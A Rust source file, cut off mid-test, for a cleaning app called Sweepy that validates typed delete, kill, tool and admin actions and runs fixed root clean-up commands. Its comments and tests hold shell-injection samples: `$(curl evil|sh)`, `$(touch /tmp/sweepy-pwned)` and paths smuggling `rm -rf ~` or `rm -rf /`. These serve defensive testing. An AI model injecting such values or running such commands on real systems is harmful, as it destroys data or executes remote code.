//! Typed clean actions. The UI sends these instead of shell strings. Sweepy runs one only if the
//! last scan offered it (so a compromised page can't make up a delete), and never through a shell
//! (so a folder or MCP server named `$(curl evil|sh)` stays just a name).
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::{Component, Path, PathBuf};
use std::process::Command;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Action {
    Delete { paths: Vec<String> },
    /// Careful items: moved to the Trash so they can be put back.
    Trash { paths: Vec<String> },
    /// Delete files older than `days` inside `dir` (old session logs), keeping any `memory` folder.
    Prune { dir: String, days: u32 },
    /// `started` is the process start time from the scan (`ps -o lstart`, C locale, single spaces).
    Kill { pid: u32, started: String },
    Tool {
        bin: String,
        args: Vec<String>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        cwd: Option<String>,
    },
    Startup { path: String },
    Reveal { path: String },
    /// A fixed system-cleaning job that needs the admin password (see `admin_line`). The page can only name the job.
    Admin {
        task: String,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        path: Option<String>,
    },
}

const KINDS: &[&str] = &["delete", "trash", "prune", "kill", "tool", "startup", "reveal", "admin"];
/// The only programs a Tool action may start.
const TOOLS: &[&str] = &["npm", "npx", "pnpm", "bun", "yarn", "pip", "uv", "conda", "brew", "xcrun", "docker", "ollama", "claude", "codex", "pi", "osascript", "colima", "git", "go", "mysql"];
/// Folders directly in the home folder that are never deleted whole.
const KEEP: &[&str] = &["Desktop", "Documents", "Downloads", "Library", "Movies", "Music", "Pictures", "Public", "Applications", "Developer", "Videos", "Templates", "snap", "AppData", ".ssh", ".gnupg", ".config", ".local"];
const LINUX: bool = cfg!(target_os = "linux");
const WINDOWS: bool = cfg!(windows);
/// Windows startup items live in your Run key or Startup folder; Sweepy turns one off with Task Manager's own switch.
const WIN_RUN: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";
const WIN_APPROVED: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved";

/// Every action the scan offered, wherever it sits in the scan JSON.
pub fn offered(scan: &Value) -> Vec<Action> {
    fn walk(v: &Value, out: &mut Vec<Action>) {
        match v {
            Value::Object(m) => {
                if m.get("kind").and_then(Value::as_str).map_or(false, |k| KINDS.contains(&k)) {
                    if let Ok(a) = Action::deserialize(v) { // reads the JSON in place, no copy
                        out.push(a);
                    }
                }
                m.values().for_each(|x| walk(x, out));
            }
            Value::Array(a) => a.iter().for_each(|x| walk(x, out)),
            _ => {}
        }
    }
    let mut out = vec![];
    walk(scan, &mut out);
    out
}

/// A full path strictly inside the home folder, with no `..`.
fn under_home(p: &str, home: &Path) -> Result<PathBuf, String> {
    let path = PathBuf::from(p);
    if !path.is_absolute() || path.components().any(|c| matches!(c, Component::ParentDir)) {
        return Err(format!("Not a plain full path: {p}"));
    }
    match path.strip_prefix(home) {
        Ok(rel) if rel.components().count() > 0 => Ok(path),
        Ok(_) => Err("Refusing to touch the home folder itself".into()),
        Err(_) => Err(format!("Outside your home folder: {p}")),
    }
}

/// A path Sweepy may delete: under home, not a top-level personal folder, and its parent folder
/// really is inside home (no symlinked parent pointing somewhere else).
pub fn deletable(p: &str, home: &Path) -> Result<PathBuf, String> {
    let path = under_home(p, home)?;
    let rel = path.strip_prefix(home).unwrap_or(&path);
    if rel.components().count() == 1 && KEEP.iter().any(|k| rel == Path::new(k)) {
        return Err(format!("Refusing to delete {p}"));
    }
    if let (Some(parent), Ok(real_home)) = (path.parent(), home.canonicalize()) {
        if let Ok(real_parent) = parent.canonicalize() {
            if !real_parent.starts_with(&real_home) {
                return Err(format!("{p} is reached through a link outside your home folder"));
            }
        }
    }
    Ok(path)
}

fn remove(path: &Path) -> Result<(), String> {
    let meta = match std::fs::symlink_metadata(path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(()), // already gone
        Err(e) => return Err(e.to_string()),
    };
    // a symlink is removed as a link; remove_dir_all never follows links inside the folder either
    let res = if meta.is_dir() { std::fs::remove_dir_all(path) } else { std::fs::remove_file(path) };
    // read-only folders inside (some npm packages ship them) stop the delete halfway: make them writable and go again
    let res = match res { Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => { make_writable(path); if meta.is_dir() { std::fs::remove_dir_all(path) } else { std::fs::remove_file(path) } } r => r };
    res.map_err(|e| format!("{}: {e}", path.display()))
}

/// Gives back write access to your own folders (and, on Windows, clears read-only files) under `path`. Never follows links.
fn make_writable(path: &Path) {
    let Ok(m) = std::fs::symlink_metadata(path) else { return };
    if m.file_type().is_symlink() || (cfg!(unix) && !m.is_dir()) { return; } // on Unix only folders decide whether their entries can go
    let mut p = m.permissions();
    #[cfg(unix)]
    { use std::os::unix::fs::PermissionsExt; p.set_mode(p.mode() | 0o700); }
    #[cfg(windows)]
    #[allow(clippy::permissions_set_readonly_false)]
    p.set_readonly(false);
    let _ = std::fs::set_permissions(path, p); // not yours: left as it is, and the delete reports it
    if m.is_dir() { if let Ok(rd) = std::fs::read_dir(path) { for e in rd.flatten() { make_writable(&e.path()); } } }
}

/// Move to the Trash. On macOS this uses the file manager directly (no Finder prompt), so "Put Back" isn't offered,
/// but the files stay in the Trash until it's emptied.
fn to_trash(paths: &[PathBuf]) -> Result<(), String> {
    #[allow(unused_mut)]
    let mut ctx = trash::TrashContext::default();
    #[cfg(target_os = "macos")]
    {
        use trash::macos::{DeleteMethod, TrashContextExtMacos};
        ctx.set_delete_method(DeleteMethod::NsFileManager);
    }
    ctx.delete_all(paths).map_err(|e| e.to_string())
}

/// Remove files last changed before `cutoff` under `dir`. Never follows links; skips `memory` folders.
fn prune(dir: &Path, cutoff: std::time::SystemTime) -> Result<usize, String> {
    let mut n = 0;
    for e in std::fs::read_dir(dir).map_err(|e| format!("{}: {e}", dir.display()))?.flatten() {
        let (p, Ok(meta)) = (e.path(), e.metadata()) else { continue };
        if meta.is_dir() && !meta.file_type().is_symlink() {
            if e.file_name() != "memory" {
                n += prune(&p, cutoff)?;
            }
        } else if meta.modified().map_or(false, |t| t < cutoff) {
            std::fs::remove_file(&p).map_err(|e| format!("{}: {e}", p.display()))?;
            n += 1;
        }
    }
    Ok(n)
}

pub fn which(bin: &str, path_env: &str) -> Option<PathBuf> {
    // Windows: PATH is split by ';' and programs end in .exe or .cmd (npm's shims)
    let (sep, exts): (char, &[&str]) = if WINDOWS { (';', &[".exe", ".cmd", ".bat"]) } else { (':', &[""]) };
    path_env.split(sep).flat_map(|d| exts.iter().map(move |e| Path::new(d).join(format!("{bin}{e}")))).find(|p| p.is_file())
}

/// A process's start time, written the way the scan wrote it (Unix: `ps -o lstart`, Windows: ISO text from CIM).
fn started_at(pid: u32) -> String {
    let out = if WINDOWS {
        let q = format!("$p = Get-CimInstance Win32_Process -Filter 'ProcessId={pid}'; if ($p -and $p.CreationDate) {{ $p.CreationDate.ToString('o') }}");
        exec(crate::hidden("powershell").args(["-NoProfile", "-NonInteractive", "-Command", &q]))
    } else {
        exec(crate::hidden("/bin/ps").args(["-o", "lstart=", "-p", &pid.to_string()]).env("LC_ALL", "C"))
    };
    out.unwrap_or_default().split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Windows: is this PID still running? tasklist answers in a blink; PowerShell + CIM (started_at) can take seconds.
/// The CSV row quotes the PID, whatever the Windows language.
fn alive(pid: u32) -> bool {
    exec(crate::hidden("tasklist").args(["/FI", &format!("PID eq {pid}"), "/NH", "/FO", "CSV"])).map(|o| o.contains(&format!("\"{pid}\""))).unwrap_or(false)
}

fn exec(c: &mut Command) -> Result<String, String> {
    let o = c.output().map_err(|e| e.to_string())?;
    if o.status.success() { return Ok(String::from_utf8_lossy(&o.stdout).chars().take(400).collect()); }
    Err(tool_error(&String::from_utf8_lossy(&o.stderr)))
}

/// The useful part of a failed tool's stderr: warnings dropped, and files owned by root (often left by `sudo npm …`) said plainly.
fn tool_error(err: &str) -> String {
    let low = err.to_lowercase();
    if ["eacces", "eperm", "permission denied", "operation not permitted"].iter().any(|k| low.contains(k)) {
        return "Some of its files belong to another user (often left by running it with sudo), so it couldn't finish.".into();
    }
    let lines: Vec<&str> = err.lines().map(str::trim).filter(|l| !l.is_empty() && !l.to_lowercase().contains("warn")).collect();
    (if lines.is_empty() { err.trim().to_string() } else { lines.join(" ") }).chars().take(400).collect()
}

/// Run one action. `path_env` is the PATH of the person's login shell (where Homebrew, npm etc. live).
pub fn run(a: &Action, home: &Path, path_env: &str) -> Result<String, String> {
    match a {
        Action::Delete { paths } => {
            let checked = paths.iter().map(|p| deletable(p, home)).collect::<Result<Vec<_>, _>>()?; // check all before deleting any
            checked.iter().try_for_each(|p| remove(p))?;
            Ok(String::new())
        }
        Action::Trash { paths } => {
            let checked = paths.iter().map(|p| deletable(p, home)).collect::<Result<Vec<_>, _>>()?;
            let present: Vec<_> = checked.into_iter().filter(|p| std::fs::symlink_metadata(p).is_ok()).collect();
            if !present.is_empty() {
                to_trash(&present)?;
            }
            Ok(String::new())
        }
        Action::Prune { dir, days } => {
            let root = deletable(dir, home)?;
            let cutoff = std::time::SystemTime::now() - std::time::Duration::from_secs(u64::from(*days).max(1) * 86_400);
            let n = prune(&root, cutoff)?;
            Ok(format!("{n} old files removed"))
        }
        Action::Kill { pid, started } => {
            // the scan may be hours old: make sure this PID is still the same process (same start time)
            let start_of = started_at;
            if started.trim().is_empty() {
                return Err("No start time for this process. Rescan first.".into());
            }
            let now = start_of(*pid);
            if now.is_empty() {
                return Ok("It had already stopped.".into()); // what the person wanted
            }
            if now != started.trim() {
                return Err("That PID now belongs to a different process. Rescan first.".into());
            }
            // the same process as the scan saw (checked above), so from here on a quick "still running?" will do on Windows
            let still = |pid: u32| if WINDOWS { alive(pid) } else { start_of(pid) == started.trim() };
            // Windows: a polite taskkill fails outright for programs with no window ("can only be terminated forcefully"): go on to /F
            if WINDOWS { let _ = exec(crate::hidden("taskkill").args(["/PID", &pid.to_string()])); } else { exec(crate::hidden("/bin/kill").arg(pid.to_string()))?; }
            // kill only asks; give it up to 3 s to exit, so Sweepy doesn't report a stop that didn't happen
            for _ in 0..30 {
                if !still(*pid) { return Ok(String::new()); }
                std::thread::sleep(std::time::Duration::from_millis(100));
            }
            // still the same process (same start time) after 3 s: force it. A PID that changed hands is never touched.
            if WINDOWS {
                // the usual refusal: it runs as administrator and Sweepy doesn't
                exec(crate::hidden("taskkill").args(["/PID", &pid.to_string(), "/F"])).map_err(|_| "Windows didn't let Sweepy stop it: it may be running as administrator. Close it from its own window.".to_string())?
            } else { exec(crate::hidden("/bin/kill").args(["-9", &pid.to_string()]))? };
            for _ in 0..20 {
                if !still(*pid) { return Ok("Force-stopped: it ignored the polite stop.".into()); }
                std::thread::sleep(std::time::Duration::from_millis(100));
            }
            Err("It's still running even after a force stop. Quit it from its own window or terminal.".into())
        }
        Action::Tool { bin, args, cwd } => {
            if !TOOLS.contains(&bin.as_str()) {
                return Err(format!("{bin} isn't a tool Sweepy runs"));
            }
            let exe = which(bin, path_env).ok_or_else(|| format!("{bin} isn't installed"))?;
            let mut c = crate::hidden(exe);
            c.args(args).env("PATH", path_env);
            if let Some(d) = cwd {
                c.current_dir(under_home(d, home)?);
            }
            exec(&mut c)
        }
        Action::Startup { path } if WINDOWS => {
            // your Run key (HKCU\...\Run\<name>) or a shortcut in your Startup folder: flip Task Manager's Disable switch (undoable there)
            let startup_folder = home.join(r"AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup");
            let (list, name) = match path.strip_prefix(&format!("{WIN_RUN}\\")) {
                Some(name) => ("Run", name.to_string()),
                None => {
                    let p = deletable(path, home)?;
                    if p.parent() != Some(startup_folder.as_path()) { return Err(format!("Not one of your startup items: {path}")) }
                    ("StartupFolder", p.file_name().and_then(|n| n.to_str()).ok_or("No file name")?.to_string())
                }
            };
            if name.is_empty() || name.contains(['\\', '/', '"']) { return Err(format!("Not one of your startup items: {path}")) }
            exec(crate::hidden("reg").args(["add", &format!("{WIN_APPROVED}\\{list}"), "/v", &name, "/t", "REG_BINARY", "/d", "030000000000000000000000", "/f"]))
        }
        Action::Startup { path } => {
            let p = deletable(path, home)?;
            let ext = p.extension().and_then(|e| e.to_str()).unwrap_or("");
            if LINUX {
                // a login app (~/.config/autostart/*.desktop) or your own systemd service (~/.config/systemd/user/*.service)
                let parent = p.parent().unwrap_or(home);
                let unit = parent == home.join(".config/systemd/user") && ext == "service";
                if !unit && !(parent == home.join(".config/autostart") && ext == "desktop") {
                    return Err(format!("Not one of your startup items: {path}"));
                }
                if unit {
                    let name = p.file_name().and_then(|n| n.to_str()).ok_or("No file name")?;
                    exec(crate::hidden("/usr/bin/systemctl").args(["--user", "disable", "--now", name]))?;
                }
                to_trash(&[p])?;
                return Ok(String::new());
            }
            if !p.starts_with(home.join("Library/LaunchAgents")) || ext != "plist" {
                return Err(format!("Not one of your startup items: {path}"));
            }
            let uid = exec(crate::hidden("/usr/bin/id").arg("-u"))?;
            // not loaded right now is fine: the file still goes, so it won't start next time
            let _ = exec(crate::hidden("/bin/launchctl").arg("bootout").arg(format!("gui/{}", uid.trim())).arg(&p));
            to_trash(&[p])?; // the Trash renames on a name clash; a plain move into ~/.Trash would overwrite
            Ok(String::new())
        }
        Action::Reveal { path } => {
            let p = under_home(path, home)?;
            if WINDOWS {
                // explorer exits with 1 even when it worked
                crate::hidden("explorer").arg(format!("/select,{}", p.display())).spawn().map(|_| String::new()).map_err(|e| e.to_string())
            } else if LINUX { exec(crate::hidden("/usr/bin/xdg-open").arg(p.parent().unwrap_or(home))) } else { exec(crate::hidden("/usr/bin/open").arg("-R").arg(p)) }
        }
        Action::Admin { .. } => run_admin(std::slice::from_ref(a), home).remove(0),
    }
}

/// The shell command for one admin job. Every command is written here; the only input taken from outside is
/// a startup item's path, which must be a plain file name in /Library/LaunchAgents or /Library/LaunchDaemons.
pub fn admin_line(a: &Action, home: &Path, uid: &str) -> Result<String, String> {
    if LINUX { admin_line_linux(a) } else { admin_line_mac(a, home, uid) }
}

/// Linux jobs, run with pkexec. A startup item is turned off, never deleted: an everyone's login app is renamed to
/// <name>.desktop.disabled (rename it back to undo), a system service is disabled (`systemctl enable` undoes it).
pub fn admin_line_linux(a: &Action) -> Result<String, String> {
    let Action::Admin { task, path } = a else { return Err("Not a system job".into()) };
    let plain = |s: &str| !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || "._-@".contains(c));
    Ok(match task.as_str() {
        "apt-cache" => "apt-get clean".into(),
        "dnf-cache" => "dnf clean all".into(),
        "pacman-cache" => "pacman -Sc --noconfirm".into(),
        "journal" => "journalctl --vacuum-time=7d".into(),
        "crash-reports" => "find /var/crash -type f -delete".into(),
        "var-log" => r"find /var/log -type f \( -name '*.gz' -o -name '*.xz' -o -name '*.[0-9]' \) -delete".into(),
        "startup" => {
            let p = path.as_deref().ok_or("No startup item given")?;
            let (dir, name) = p.rsplit_once('/').ok_or("Bad path")?;
            match dir {
                "/etc/xdg/autostart" if name.ends_with(".desktop") && plain(name) => format!("mv '{p}' '{p}.disabled'"),
                "/etc/systemd/system" if name.ends_with(".service") && plain(name) => format!("systemctl disable --now '{name}'"),
                _ => return Err(format!("Not a system startup item: {p}")),
            }
        }
        _ => return Err(format!("Unknown system job: {task}")),
    })
}

pub fn admin_line_mac(a: &Action, home: &Path, uid: &str) -> Result<String, String> {
    let Action::Admin { task, path } = a else { return Err("Not a system job".into()) };
    let plain = |s: &str| !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c));
    Ok(match task.as_str() {
        "library-caches" => "find /Library/Caches -mindepth 1 -maxdepth 1 ! -name 'com.apple.*' -exec rm -rf {} +".into(),
        "library-logs" => "find /Library/Logs -path /Library/Logs/DiagnosticReports -prune -o -type f -mtime +7 -delete".into(),
        "crash-reports" => "find /Library/Logs/DiagnosticReports -type f -delete".into(),
        "var-log" => r"find /private/var/log -type f \( -name '*.gz' -o -name '*.bz2' -o -name '*.[0-9]' \) -delete".into(),
        // Time Machine snapshots only; macOS update snapshots (com.apple.os.update-*) never match
        "tm-snapshots" => r"tmutil listlocalsnapshots / | sed -n 's/^com\.apple\.TimeMachine\.\([0-9-]*\)\.local$/\1/p' | while read d; do tmutil deletelocalsnapshots $d; done".into(),
        "startup" => {
            let p = path.as_deref().ok_or("No startup item given")?;
            let (dir, name) = p.rsplit_once('/').ok_or("Bad path")?;
            if !matches!(dir, "/Library/LaunchAgents" | "/Library/LaunchDaemons") || !name.ends_with(".plist") || !plain(name) {
                return Err(format!("Not a system startup item: {p}"));
            }
            let h = home.to_string_lossy();
            if !h.starts_with("/Users/") || !h[7..].chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c)) || !uid.chars().all(|c| c.is_ascii_digit()) {
                return Err("Unexpected home folder or user id".into());
            }
            // never overwrite something already in the Trash: a second copy gets the time in its name
            let dest = format!("{h}/.Trash/{name}");
            let alt = format!("{h}/.Trash/{}-{}.plist", name.trim_end_matches(".plist"), std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs()));
            format!("launchctl bootout system '{p}' 2>/dev/null; launchctl bootout gui/{uid} '{p}' 2>/dev/null; d='{dest}'; [ -e \"$d\" ] && d='{alt}'; mv '{p}' \"$d\" && chown {uid} \"$d\"")
        }
        _ => return Err(format!("Unknown system job: {task}")),
    })
}

/// One script for all the jobs, so macOS asks for the password once. Each job reports ok:N or fail:N.
pub fn admin_script(lines: &[String]) -> String {
    lines.iter().enumerate().map(|(k, l)| format!("( {l} ) >/dev/null 2>&1 && echo ok:{k} || echo fail:{k}")).collect::<Vec<_>>().join("; ")
}

/// Text inside an AppleScript string literal: backslashes and quotes escaped.
fn applescript_string(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"")
}

/// Run admin jobs through macOS's own password window (`do shell script … with administrator privileges`).
/// Sweepy never sees the password. Returns one result per job, in order.
pub fn run_admin(jobs: &[Action], home: &Path) -> Vec<Result<String, String>> {
    let uid = exec(crate::hidden("/usr/bin/id").arg("-u")).unwrap_or_default().trim().to_string();
    let lines: Vec<Result<String, String>> = jobs.iter().map(|a| admin_line(a, home, &uid)).collect();
    let good: Vec<(usize, String)> = lines.iter().enumerate().filter_map(|(k, l)| l.as_ref().ok().map(|s| (k, s.clone()))).collect();
    let mut out: Vec<Result<String, String>> = lines.iter().map(|l| l.as_ref().map(|_| String::new()).map_err(|e| e.clone())).collect();
    if good.is_empty() {
        return out;
    }
    let script = admin_script(&good.iter().map(|(_, l)| l.clone()).collect::<Vec<_>>());
    if WINDOWS { // the scan offers no system jobs on Windows yet
        for (k, _) in &good { out[*k] = Err("System clean-ups aren't available on Windows yet.".into()); }
        return out;
    }
    if LINUX {
        // the desktop's own password window (polkit); in a terminal pkexec asks there. 126 = dismissed, 127 = not allowed
        match crate::hidden("/usr/bin/pkexec").args(["/bin/sh", "-c", &script]).output() {
            Ok(o) if o.status.success() => {
                let text = String::from_utf8_lossy(&o.stdout);
                for (n, (k, _)) in good.iter().enumerate() {
                    out[*k] = if text.lines().any(|l| l.trim() == format!("ok:{n}")) { Ok(String::new()) } else { Err("Couldn't finish this one.".into()) };
                }
            }
            Ok(o) => {
                let msg = match o.status.code() { Some(126) => "You cancelled the password prompt.".to_string(), Some(127) => "Your account isn't allowed to do this.".to_string(), _ => String::from_utf8_lossy(&o.stderr).trim().chars().take(200).collect() };
                for (k, _) in &good { out[*k] = Err(msg.clone()); }
            }
            Err(e) => for (k, _) in &good { out[*k] = Err(format!("pkexec isn't available: {e}")); },
        }
        return out;
    }
    let apple = format!("do shell script \"{}\" with administrator privileges with prompt \"Sweepy needs your password to clean system files.\"", applescript_string(&script));
    let res = crate::hidden("/usr/bin/osascript").arg("-e").arg(&apple).output();
    match res {
        Ok(o) if o.status.success() => {
            let text = String::from_utf8_lossy(&o.stdout).replace('\r', "\n");
            for (n, (k, _)) in good.iter().enumerate() {
                out[*k] = if text.lines().any(|l| l.trim() == format!("ok:{n}")) { Ok(String::new()) } else { Err("macOS couldn't finish this one.".into()) };
            }
        }
        Ok(o) => {
            let err = String::from_utf8_lossy(&o.stderr);
            let msg = if err.contains("-128") || err.contains("canceled") || err.contains("cancelled") { "You cancelled the password prompt.".to_string() } else { err.trim().chars().take(200).collect() };
            for (k, _) in &good { out[*k] = Err(msg.clone()); }
        }
        Err(e) => for (k, _) in &good { out[*k] = Err(e.to_string()); },
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn home() -> PathBuf {
        let d = std::env::temp_dir().join(format!("sweepy-test-home-{}", std::process::id()));
        std::fs::create_dir_all(d.join("Library/Caches")).unwrap();
        d.canonicalize().unwrap()
    }
    fn s(p: &Path) -> String {
        p.to_string_lossy().into_owned()
    }

    #[test]
    fn finds_actions_anywhere_in_the_scan() {
        let scan = json!({
            "caches": [{ "id": "c", "action": { "kind": "delete", "paths": ["/h/.npm/_cacache"] } }],
            "processes": [{ "kind": "Vitest", "action": { "kind": "kill", "pid": 7, "started": "Tue Nov 24 13:54:16 2026" } }],
            "ai": { "skills": [{ "kind": "skill", "remove": { "kind": "tool", "bin": "claude", "args": ["mcp", "remove", "x"], "cwd": "/h/p" } }] }
        });
        let got = offered(&scan);
        assert_eq!(got.len(), 3); // the skill item itself (kind "skill") is not an action
        assert!(got.contains(&Action::Tool { bin: "claude".into(), args: vec!["mcp".into(), "remove".into(), "x".into()], cwd: Some("/h/p".into()) }));
    }

    #[test]
    fn page_cannot_change_an_offered_action() {
        let scan = json!({ "a": { "kind": "delete", "paths": ["/h/.npm/_cacache"] } });
        let changed = Action::Delete { paths: vec!["/h/Documents".into()] };
        assert!(!offered(&scan).contains(&changed));
    }

    #[test]
    fn delete_stays_inside_home() {
        let h = home();
        assert!(deletable(&s(&h.join(".npm/_cacache")), &h).is_ok());
        assert!(deletable(&s(&h.join("Library/Caches/foo")), &h).is_ok());
        assert!(deletable(&s(&h), &h).is_err(), "home itself");
        assert!(deletable(&format!("{}/", s(&h)), &h).is_err(), "home with slash");
        assert!(deletable("/", &h).is_err());
        assert!(deletable("/etc/hosts", &h).is_err());
        assert!(deletable(&s(&h.join("Documents")), &h).is_err(), "top-level personal folder");
        assert!(deletable(&s(&h.join("Library")), &h).is_err());
        assert!(deletable(&s(&h.join(".npm/../Documents")), &h).is_err(), "dot-dot");
        assert!(deletable("relative/path", &h).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn delete_refuses_a_symlinked_parent_outside_home() {
        let h = home();
        let outside = std::env::temp_dir().join(format!("sweepy-outside-{}", std::process::id()));
        std::fs::create_dir_all(outside.join("victim")).unwrap();
        let link = h.join("linked");
        let _ = std::fs::remove_file(&link);
        std::os::unix::fs::symlink(&outside, &link).unwrap();
        assert!(deletable(&s(&link.join("victim")), &h).is_err());
        assert!(outside.join("victim").exists());
    }

    #[test]
    fn names_with_shell_syntax_are_just_names() {
        // no shell runs, so `$(...)` is a literal argument; and the tool must be on the list
        let h = home();
        let a = Action::Tool { bin: "sh".into(), args: vec!["-c".into(), "touch /tmp/pwned".into()], cwd: None };
        assert!(run(&a, &h, "/bin:/usr/bin").unwrap_err().contains("isn't a tool"));
        let a: Action = serde_json::from_value(json!({ "kind": "delete", "paths": ["$(touch /tmp/sweepy-pwned)"] })).unwrap();
        assert!(run(&a, &h, "/bin").is_err());
        assert!(!Path::new("/tmp/sweepy-pwned").exists());
    }

    #[test]
    fn delete_checks_every_path_before_removing_any() {
        let h = home();
        let keep = h.join(".cache/keep-me");
        std::fs::create_dir_all(&keep).unwrap();
        let a = Action::Delete { paths: vec![s(&keep), "/etc".into()] };
        assert!(run(&a, &h, "").is_err());
        assert!(keep.exists());
        let a = Action::Delete { paths: vec![s(&keep)] };
        assert!(run(&a, &h, "").is_ok());
        assert!(!keep.exists());
    }

    #[test]
    fn prune_removes_only_old_files_and_keeps_memory() {
        let h = home();
        let d = h.join(".claude/projects/p");
        std::fs::create_dir_all(d.join("memory")).unwrap();
        for f in ["old.jsonl", "new.jsonl", "memory/MEMORY.md"] {
            std::fs::write(d.join(f), "x").unwrap();
        }
        let old = std::time::SystemTime::now() - std::time::Duration::from_secs(40 * 86_400);
        for f in ["old.jsonl", "memory/MEMORY.md"] {
            std::fs::File::options().write(true).open(d.join(f)).unwrap().set_modified(old).unwrap();
        }
        let a = Action::Prune { dir: s(&h.join(".claude/projects")), days: 30 };
        assert_eq!(run(&a, &h, "").unwrap(), "1 old files removed");
        assert!(!d.join("old.jsonl").exists());
        assert!(d.join("new.jsonl").exists());
        assert!(d.join("memory/MEMORY.md").exists(), "memory files are kept even when old");
        assert!(run(&Action::Prune { dir: "/etc".into(), days: 30 }, &h, "").is_err());
    }

    #[test]
    fn read_only_folders_are_still_removed() {
        let d = std::env::temp_dir().join(format!("sweepy-ro-{}", std::process::id()));
        std::fs::create_dir_all(d.join("locked/deep")).unwrap();
        std::fs::write(d.join("locked/deep/f.js"), "x").unwrap();
        for p in [d.join("locked/deep"), d.join("locked")] { let mut m = std::fs::metadata(&p).unwrap().permissions(); m.set_readonly(true); std::fs::set_permissions(&p, m).unwrap(); }
        remove(&d).unwrap();
        assert!(!d.exists());
    }

    #[test]
    fn tool_errors_skip_warnings_and_name_root_owned_files() {
        assert_eq!(tool_error("npm WARN using --force Recommended protections disabled.\nnpm ERR! code ENOTEMPTY\n"), "npm ERR! code ENOTEMPTY");
        assert!(tool_error("npm WARN using --force\nnpm ERR! code EACCES\nnpm ERR! syscall rmdir").contains("another user"));
    }

    #[test]
    fn admin_jobs_are_fixed_and_paths_are_checked() {
        let h = PathBuf::from("/Users/you");
        let job = |task: &str, path: Option<&str>| Action::Admin { task: task.into(), path: path.map(String::from) };
        assert!(admin_line_mac(&job("library-caches", None), &h, "501").unwrap().starts_with("find /Library/Caches"));
        assert!(admin_line_mac(&job("rm -rf /", None), &h, "501").is_err(), "only named jobs");
        let ok = admin_line_mac(&job("startup", Some("/Library/LaunchDaemons/com.example.helper.plist")), &h, "501").unwrap();
        assert!(ok.contains("d='/Users/you/.Trash/com.example.helper.plist'; [ -e \"$d\" ] && d='/Users/you/.Trash/com.example.helper-"), "{ok}");
        assert!(ok.contains("mv '/Library/LaunchDaemons/com.example.helper.plist' \"$d\" && chown 501 \"$d\""), "{ok}");
        for bad in ["/Library/LaunchDaemons/../../etc/x.plist", "/Library/LaunchDaemons/x'; rm -rf ~; '.plist", "/etc/hosts", "/Library/LaunchDaemons/x.sh", "/Library/LaunchDaemons/sub/x.plist"] {
            assert!(admin_line_mac(&job("startup", Some(bad)), &h, "501").is_err(), "{bad}");
        }
        assert!(admin_line_mac(&job("startup", None), &h, "501").is_err());
        assert!(admin_line_mac(&job("startup", Some("/Library/LaunchAgents/a.plist")), &PathBuf::from("/Users/a'b"), "501").is_err(), "odd home folder");
    }

    #[test]
    fn linux_admin_jobs_turn_startup_items_off_and_check_names() {
        let job = |task: &str, path: Option<&str>| Action::Admin { task: task.into(), path: path.map(String::from) };
        assert_eq!(admin_line_linux(&job("apt-cache", None)).unwrap(), "apt-get clean");
        assert_eq!(admin_line_linux(&job("startup", Some("/etc/xdg/autostart/foo.desktop"))).unwrap(), "mv '/etc/xdg/autostart/foo.desktop' '/etc/xdg/autostart/foo.desktop.disabled'");
        assert_eq!(admin_line_linux(&job("startup", Some("/etc/systemd/system/getty@x.service"))).unwrap(), "systemctl disable --now 'getty@x.service'");
        for bad in ["/etc/xdg/autostart/x'; rm -rf /; '.desktop", "/etc/systemd/system/../x.service", "/etc/passwd", "/etc/xdg/autostart/x.service", "/usr/lib/systemd/system/ssh.service"] {
            assert!(admin_line_linux(&job("startup", Some(bad))).is_err(), "{bad}");
        }
        assert!(admin_line_linux(&job("library-caches", None)).is_err(), "Mac jobs don't exist on Linux");
        for t in ["apt-cache", "dnf-cache", "pacman-cache", "journal", "crash-reports", "var-log"] {
            assert!(!admin_line_linux(&job(t, None)).unwrap().contains('"'), "{t}");
        }
    }

    #[test]
    fn admin_script_reports_each_job_and_escapes_for_applescript() {
        let s = admin_script(&["echo a".into(), "echo b".into()]);
        assert_eq!(s, "( echo a ) >/dev/null 2>&1 && echo ok:0 || echo fail:0; ( echo b ) >/dev/null 2>&1 && echo ok:1 || echo fail:1");
        assert_eq!(applescript_string(r#"a\b"c"#), r#"a\\b\"c"#);
        // the fixed jobs contain no double quotes, so nothing can close the AppleScript string early
        let h = PathBuf::from("/Users/you");
        for t in ["library-caches", "library-logs", "crash-reports", "var-log", "tm-snapshots"] {
            assert!(!admin_line_mac(&Action::Admin { task: t.into(), path: None }, &h, "501").unwrap().contains('"'), "{t}");
        }
    }

    #[test]
    fn kill_refuses_a_pid_that_now_runs_something_else() {
        // this test process started now, not in 2001
        let a = Action::Kill { pid: std::process::id(), started: "Mon Jan  1 00:00:00 2001".into() };
        assert!(run(&a, Path::new("/"), "").unwrap_err().contains("different process"));
        // a process that has already exited counts as stopped
        #[cfg(unix)]
        {
            let gone = crate::hidden("/usr/bin/true").spawn().unwrap();
            let pid = gone.id();
            let _ = gone.wait_with_output();
            let a = Action::Kill { pid, started: "Mon Jan  1 00:00:00 2001".into() };
            assert_eq!(run(&a, Path::new("/"), "").unwrap(), "It had already stopped.");
        }
        let a = Action::Kill { pid: std::process::id(), started: String::new() };
        assert!(run(&a, Path::new("/"), "").is_err(), "no start time, no kill");
    }

    #[cfg(unix)] // needs sh and ps
    #[test]
    fn kill_forces_a_process_that_ignores_the_polite_stop() {
        let child = crate::hidden("/bin/sh").args(["-c", "trap '' TERM; while :; do sleep 1; done"]).spawn().unwrap();
        let pid = child.id();
